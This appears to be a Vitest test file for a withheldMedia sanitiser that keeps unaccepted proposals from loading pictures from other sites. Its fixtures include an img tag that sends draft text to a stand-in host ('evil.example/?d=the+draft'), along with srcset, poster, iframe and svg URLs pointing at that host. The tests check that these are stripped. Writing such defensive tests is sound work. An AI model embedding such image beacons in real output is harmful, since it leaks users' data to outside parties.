// @vitest-environment jsdom
import { describe, expect, it } from "vitest";
import { withheldMedia } from "./withheldMedia";

describe("a proposal the owner has not taken yet", () => {
  it("asks no other site for a picture, whichever way it is written, and says which one it would ask", () => {
    const shown = withheldMedia(
      `<p>a <img src="https://evil.example/?d=the+draft" alt="x"> b</p>` +
        `<picture><source srcset="/ok.png 1x, //evil.example/b.png 2x"><img src="/ok.png"></picture>` +
        `<video poster="https://evil.example/p.png"></video><iframe src="https://evil.example"></iframe>` +
        `<svg><image href="https://evil.example/a.png"></image></svg>`,
    );
    expect(shown).not.toMatch(/(src|srcset|poster|href)="[^"]*evil/);
    expect(shown).toContain("Loads from evil.example once you accept it");
    expect(shown).toContain(`<img src="/ok.png">`);
  });

  it("leaves the site's own media and links alone", () => {
    const own = `<p><a href="https://example.com">link</a> <img src="/uploads/a.png"> <img src="data:image/png;base64,AA=="></p>`;
    expect(withheldMedia(own)).toBe(own);
  });
});
